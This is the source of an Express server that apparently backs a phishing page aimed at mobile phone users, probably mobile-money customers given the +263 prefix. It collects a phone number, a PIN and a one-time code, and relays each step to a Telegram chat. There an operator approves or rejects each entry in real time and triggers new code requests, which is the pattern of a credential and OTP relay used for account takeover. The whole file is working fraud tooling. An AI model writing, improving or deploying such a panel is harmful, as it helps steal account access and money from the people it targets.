const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname)));

const sessions = new Map();

function normalizePhone(raw) {
  const digits = String(raw || "").replace(/\D/g, "");
  if (digits.length === 10 && digits.startsWith("0")) return `+263${digits.slice(1)}`;
  if (digits.length === 9) return `+263${digits}`;
  if (digits.length >= 10 && digits.length <= 15) return `+${digits}`;
  return null;
}

function makeRefCode() {
  return `REF-${Math.random().toString(36).slice(2, 6).toUpperCase()}`;
}

async function telegramApi(method, payload) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  if (!token) {
    console.error("Missing TELEGRAM_BOT_TOKEN");
    return { ok: false, description: "Missing TELEGRAM_BOT_TOKEN" };
  }

  const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload)
  });

  const data = await res.json();
  if (!data.ok) {
    console.error(`Telegram ${method} failed:`, data);
  }
  return data;
}

function formatApplicationCard(session, stageText, eligibilityText = "pending") {
  const pinLine = session.pinSubmitted ? "****" : "";
  const otpLine = session.codeSubmitted ? "••••••" : "";

  return (
    `🔔 <b>Verification Request</b>\n` +
    `👤 <code>${session.refCode}</code>\n` +
    `📞 <code>${session.phone}</code>\n` +
    `🔐 <code>${session.id}</code>\n` +
    `💌 VERIFICATION MESSAGE\n` +
    `🔢 OTP: ${otpLine}\n` +
    `🖋️ PIN: ${pinLine}\n` +
    `📊 Eligibility: ${eligibilityText}\n` +
    `⚙️ Stage: ${stageText}`
  );
}

async function sendDecisionPrompt(session, stageType) {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!chatId) {
    console.error("Missing TELEGRAM_CHAT_ID");
    return { ok: false, description: "Missing TELEGRAM_CHAT_ID" };
  }

  const stageText =
    stageType === "PIN"
      ? "PIN submitted — awaiting admin decision"
      : "Verification code submitted — awaiting final decision";

  return telegramApi("sendMessage", {
    chat_id: chatId,
    text: formatApplicationCard(session, stageText, "pending"),
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [
        [
          { text: "✅ Accept", callback_data: `approve:${stageType}:${session.id}` },
          { text: "❌ Reject", callback_data: `reject:${stageType}:${session.id}` }
        ]
      ]
    }
  });
}

// Start or submit Phone + PIN
app.post("/api/submit-pin", async (req, res) => {
  const phone = normalizePhone(req.body.phone);
  const pin = String(req.body.pin || "").trim();

  if (!phone) {
    return res.status(400).json({ error: "Please enter a valid phone number." });
  }
  if (!/^\d{4}$/.test(pin)) {
    return res.status(400).json({ error: "Please enter a 4-digit PIN." });
  }

  let session = req.body.sessionId ? sessions.get(req.body.sessionId) : null;
  if (!session) {
    const id = `${Date.now().toString(36)}-${Math.random().toString(36).slice(2, 6)}`;
    session = {
      id,
      refCode: makeRefCode(),
      phone,
      pinSubmitted: true,
      codeSubmitted: false,
      status: "PENDING_PIN"
    };
    sessions.set(id, session);
  } else {
    session.phone = phone;
    session.pinSubmitted = true;
    session.codeSubmitted = false;
    session.status = "PENDING_PIN";
  }

  const tgRes = await sendDecisionPrompt(session, "PIN");
  if (tgRes && !tgRes.ok) {
    return res.status(502).json({ error: `Telegram error: ${tgRes.description || "Failed to send"}` });
  }

  return res.json({
    sessionId: session.id,
    refCode: session.refCode,
    phone: session.phone,
    status: session.status
  });
});

// Resend verification code notification
app.post("/api/resend-code", async (req, res) => {
  const session = sessions.get(req.body.sessionId);
  if (!session) {
    return res.status(404).json({ error: "Session not found. Please start over." });
  }

  session.status = "CODE_READY";
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (chatId) {
    await telegramApi("sendMessage", {
      chat_id: chatId,
      text:
        `🔔 <b>New verification message requested</b>\n` +
        `👤 <code>${session.refCode}</code>\n` +
        `📞 <code>${session.phone}</code>`,
      parse_mode: "HTML"
    });
  }

  return res.json({ ok: true, status: session.status });
});

// Submit 6-digit verification code
app.post("/api/submit-code", async (req, res) => {
  const session = sessions.get(req.body.sessionId);
  const code = String(req.body.code || "").trim();

  if (!session) {
    return res.status(404).json({ error: "Session not found. Please start over." });
  }
  if (!/^\d{6}$/.test(code)) {
    return res.status(400).json({ error: "Please enter a 6-digit verification code." });
  }

  session.codeSubmitted = true;
  session.status = "PENDING_CODE";
  const tgRes = await sendDecisionPrompt(session, "CODE");
  if (tgRes && !tgRes.ok) {
    return res.status(502).json({ error: `Telegram error: ${tgRes.description || "Failed to send"}` });
  }

  return res.json({
    sessionId: session.id,
    refCode: session.refCode,
    status: session.status
  });
});

// Poll current session status
app.get("/api/session/:id", (req, res) => {
  const session = sessions.get(req.params.id);
  if (!session) {
    return res.status(404).json({ error: "Session not found." });
  }
  return res.json({
    sessionId: session.id,
    refCode: session.refCode,
    phone: session.phone,
    status: session.status
  });
});

// Telegram button callback webhook
app.post("/api/telegram-webhook", async (req, res) => {
  const cb = req.body && req.body.callback_query;
  if (!cb) return res.sendStatus(200);

  const authorizedChatId = String(process.env.TELEGRAM_CHAT_ID || "");
  if (authorizedChatId && String(cb.message.chat.id) !== authorizedChatId) {
    await telegramApi("answerCallbackQuery", {
      callback_query_id: cb.id,
      text: "Unauthorized user.",
      show_alert: true
    });
    return res.sendStatus(200);
  }

  const [action, stageType, sessionId] = String(cb.data || "").split(":");
  const session = sessions.get(sessionId);

  if (!session) {
    await telegramApi("answerCallbackQuery", {
      callback_query_id: cb.id,
      text: "Session expired or server restarted.",
      show_alert: true
    });
    return res.sendStatus(200);
  }

  let alertToast = "";
  let stageSummary = "";
  let eligibilitySummary = "pending";

  if (stageType === "PIN") {
    if (action === "approve") {
      session.status = "PIN_APPROVED";
      alertToast = "✅ PIN Accepted";
      stageSummary = "PIN accepted — client entering verification code";
    } else {
      session.status = "WRONG_PIN";
      alertToast = "❌ Wrong PIN";
      stageSummary = "Rejected — Wrong PIN shown to client";
      eligibilitySummary = "rejected";
    }
  } else if (stageType === "CODE") {
    if (action === "approve") {
      session.status = "VERIFIED";
      alertToast = "✅ Code Accepted";
      stageSummary = "Accepted — client notified (<10 mins)";
      eligibilitySummary = "approved";
    } else {
      session.status = "WRONG_CODE";
      alertToast = "❌ Wrong verification code";
      stageSummary = "Rejected — Wrong verification code shown to client";
      eligibilitySummary = "rejected";
    }
  }

  await telegramApi("answerCallbackQuery", {
    callback_query_id: cb.id,
    text: alertToast
  });

  await telegramApi("editMessageText", {
    chat_id: cb.message.chat.id,
    message_id: cb.message.message_id,
    text: formatApplicationCard(session, stageSummary, eligibilitySummary),
    parse_mode: "HTML",
    reply_markup: { inline_keyboard: [] }
  });

  return res.sendStatus(200);
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.listen(PORT, async () => {
  console.log(`Server running on port ${PORT}`);
  const externalUrl = process.env.RENDER_EXTERNAL_URL;
  if (externalUrl && process.env.TELEGRAM_BOT_TOKEN) {
    await telegramApi("setWebhook", {
      url: `${externalUrl}/api/telegram-webhook`,
      allowed_updates: ["callback_query", "message"]
    });
  }
});
